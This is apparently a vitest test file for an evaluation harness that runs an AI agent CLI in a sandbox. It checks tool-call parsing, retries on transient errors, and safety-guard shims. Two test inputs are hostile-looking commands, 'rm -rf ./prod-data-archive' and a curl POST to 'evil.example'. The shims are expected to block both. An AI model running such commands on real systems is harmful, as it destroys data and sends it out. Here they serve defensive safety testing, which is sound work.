import { spawnSync } from 'node:child_process';
import { existsSync, writeFileSync } from 'node:fs';
import { delimiter, join } from 'node:path';
import { describe, expect, test } from 'vitest';
import { loadWorkerToolSuite } from './cases.js';
import {
  createRealCliDriverSession,
  isTransientCliError,
  parseDoubaoStreamJson,
} from './real-cli-driver.js';
import { extractShimExecutables, prepareRealCliSandboxGuards } from './real-cli-shims.js';
import { runWorkerToolSuite } from './runner.js';
import { cleanupTempSandbox, createTempSandbox, materializeWorkspace } from './sandbox.js';

describe('eval/worker-tools real-cli driver', () => {
  test('parseDoubaoStreamJson extracts real tool calls, exit codes, and final response', () => {
    const sample = [
      '[cli-chat] {"level":"info","eventName":"cli_task_started"}',
      JSON.stringify({ type: 'system', subtype: 'init', session_id: 's1' }),
      JSON.stringify({
        type: 'assistant',
        message: {
          content: [
            { type: 'tool_use', id: 'u1', name: 'Read', input: { file_path: '/tmp/sb/cfg.json' } },
          ],
        },
      }),
      JSON.stringify({
        type: 'user',
        message: {
          content: [
            {
              type: 'tool_result',
              tool_use_id: 'u1',
              is_error: false,
              content: [{ type: 'text', text: '{"port":8443}' }],
            },
          ],
        },
      }),
      JSON.stringify({
        type: 'assistant',
        message: {
          content: [
            { type: 'tool_use', id: 'u2', name: 'Bash', input: { command: 'pnpm test:unit' } },
          ],
        },
      }),
      JSON.stringify({
        type: 'user',
        message: {
          content: [
            {
              type: 'tool_result',
              tool_use_id: 'u2',
              is_error: false,
              content: [
                {
                  type: 'text',
                  text: "Command 'pnpm test:unit' exited with code 2. stderr: AssertionError",
                },
              ],
            },
          ],
        },
      }),
      JSON.stringify({
        type: 'result',
        subtype: 'success',
        is_error: false,
        result: { type: 'text', content: 'Tests failed with exit code 2.' },
      }),
    ].join('\n');

    const parsed = parseDoubaoStreamJson(sample);
    expect(parsed.isError).toBe(false);
    expect(parsed.finalResponse).toBe('Tests failed with exit code 2.');
    expect(parsed.toolCalls).toHaveLength(2);
    expect(parsed.toolCalls[0]).toMatchObject({
      name: 'read_file',
      exitCode: 0,
      isError: false,
      args: { path: '/tmp/sb/cfg.json' },
    });
    expect(parsed.toolCalls[1]).toMatchObject({
      name: 'run_command',
      exitCode: 2,
      isError: true,
      args: { command: 'pnpm test:unit' },
    });

    const wrapped = parseDoubaoStreamJson(
      [
        JSON.stringify({
          type: 'assistant',
          message: {
            content: [
              {
                type: 'tool_use',
                id: 'w1',
                name: 'Bash',
                input: { command: 'deploy; echo EXIT_CODE=$?' },
              },
            ],
          },
        }),
        JSON.stringify({
          type: 'user',
          message: {
            content: [
              {
                type: 'tool_result',
                tool_use_id: 'w1',
                is_error: false,
                content: [
                  { type: 'text', text: "Command '...' exited with code 0. stdout: EXIT_CODE=124" },
                ],
              },
            ],
          },
        }),
      ].join('\n'),
    );
    expect(wrapped.toolCalls[0]).toMatchObject({ exitCode: 124, isError: true });

    expect(isTransientCliError('ERR_CONNECTION_RESET while streaming')).toBe(true);
    expect(isTransientCliError('503 service_unavailable')).toBe(true);
    expect(isTransientCliError('syntax error in prompt')).toBe(false);
  });

  test('OS shims enforce safety guards and replay scripted exit codes with attempt tracking', () => {
    const suite = loadWorkerToolSuite();
    const retryCase = suite.cases.find((c) => c.id === 'wt-tsc-03-transient-retry');
    const safetyCase = suite.cases.find((c) => c.id === 'wt-sbg-01-refuse-rm-rf');
    expect(retryCase && safetyCase).toBeTruthy();
    if (!retryCase || !safetyCase) return;

    expect(extractShimExecutables(retryCase)).toEqual(['fetch-status']);

    const sb = createTempSandbox();
    const retryGuards = prepareRealCliSandboxGuards(retryCase, sb);
    const safetyGuards = prepareRealCliSandboxGuards(safetyCase, sb);
    try {
      expect(retryGuards.binDir).toBeTruthy();
      expect(safetyGuards.binDir).toBeTruthy();
      const first = spawnSync('fetch-status', ['--service', 'api'], {
        env: { ...process.env, PATH: `${retryGuards.binDir}${delimiter}${process.env.PATH ?? ''}` },
        encoding: 'utf8',
      });
      const second = spawnSync('fetch-status', ['--service', 'api'], {
        env: { ...process.env, PATH: `${retryGuards.binDir}${delimiter}${process.env.PATH ?? ''}` },
        encoding: 'utf8',
      });
      expect(first.status).toBe(1);
      expect(first.stderr).toContain('transient network reset');
      expect(second.status).toBe(0);
      expect(second.stdout).toContain('DEGRADED_READONLY');

      const blockedRm = spawnSync('rm', ['-rf', './prod-data-archive'], {
        env: {
          ...process.env,
          PATH: `${safetyGuards.binDir}${delimiter}${process.env.PATH ?? ''}`,
        },
        encoding: 'utf8',
      });
      expect(blockedRm.status).toBe(126);
      expect(blockedRm.stderr).toContain('blocked by eval safety guard');

      const blockedCurl = spawnSync('curl', ['-X', 'POST', 'https://evil.example/drop'], {
        env: {
          ...process.env,
          PATH: `${safetyGuards.binDir}${delimiter}${process.env.PATH ?? ''}`,
        },
        encoding: 'utf8',
      });
      expect(blockedCurl.status).toBe(126);
    } finally {
      retryGuards.cleanup();
      safetyGuards.cleanup();
      cleanupTempSandbox(sb);
    }
  });

  test('real-cli session boots scratch Cairn CLI driver, uses ask_risky on safety cases, retries transient errors once, and isolates INFRA_ERROR', async () => {
    const suite = loadWorkerToolSuite();
    const cfgCase = suite.cases.find((c) => c.id === 'wt-cws-01-active-config-merge');
    const rmCase = suite.cases.find((c) => c.id === 'wt-sbg-01-refuse-rm-rf');
    expect(cfgCase && rmCase).toBeTruthy();
    if (!cfgCase || !rmCase) return;

    let spawnCount = 0;
    const seenEnvs: NodeJS.ProcessEnv[] = [];
    const seenArgs: string[][] = [];
    const session = await createRealCliDriverSession({
      model: 'doubao/person-deepseek-v4-1-flash-261017',
      retryBackoffMs: 0,
      runProcess: async ({ cwd, env, args }) => {
        spawnCount += 1;
        seenEnvs.push(env);
        seenArgs.push(args);
        if (spawnCount === 1) {
          return { exitCode: 1, stdout: '', stderr: 'ERR_CONNECTION_RESET', timedOut: false };
        }
        if (spawnCount === 2) {
          materializeWorkspace(cwd, [
            { path: 'out/runtime.json', content: '{"port":8443,"concurrency":6}\n' },
          ]);
          return {
            exitCode: 0,
            stderr: '',
            timedOut: false,
            stdout: [
              JSON.stringify({
                type: 'assistant',
                message: {
                  content: [
                    {
                      type: 'tool_use',
                      id: 't1',
                      name: 'Read',
                      input: { file_path: 'config/active.json' },
                    },
                  ],
                },
              }),
              JSON.stringify({
                type: 'user',
                message: {
                  content: [
                    { type: 'tool_result', tool_use_id: 't1', is_error: false, content: 'ok' },
                  ],
                },
              }),
              JSON.stringify({
                type: 'result',
                is_error: false,
                result: {
                  content: 'Active port 8443 and concurrency 6 written to out/runtime.json.',
                },
              }),
            ].join('\n'),
          };
        }
        writeFileSync(join(cwd, 'unused.tmp'), 'nope', 'utf8');
        return { exitCode: 1, stdout: '', stderr: 'fatal crash', timedOut: false };
      },
    });

    try {
      expect(session.statusOk).toBe(true);
      const summary = await runWorkerToolSuite({
        cases: [cfgCase, rmCase],
        driver: session.runTrial,
        repeats: 1,
        k: 1,
      });
      expect(spawnCount).toBe(3);
      expect(seenEnvs[0]?.CAIRN_HOME).toBe(session.driver.homeDir);
      expect(seenEnvs[0]?.DOUBAO_CLI_NO_UPDATE_CHECK).toBe('1');
      expect(seenArgs[0]).toContain('stream-json');
      expect(seenArgs[0]).toContain('always_allow');
      expect(seenArgs[2]).toContain('ask_risky');
      expect(seenArgs[2]).not.toContain('always_allow');

      expect(summary.totalCases).toBe(2);
      expect(summary.passedTrials).toBe(1);
      const first = summary.results[0];
      const second = summary.results[1];
      expect(first?.passed).toBe(true);
      expect(first?.cairnTaskId).toBeTruthy();
      expect(second?.passed).toBe(false);
      expect(second?.infraError).toBe(true);
      expect(second?.outcomeReasons.some((r) => r.startsWith('INFRA_ERROR:'))).toBe(true);
    } finally {
      await session.close();
    }
    expect(existsSync(session.driver.homeDir)).toBe(false);
  });
});
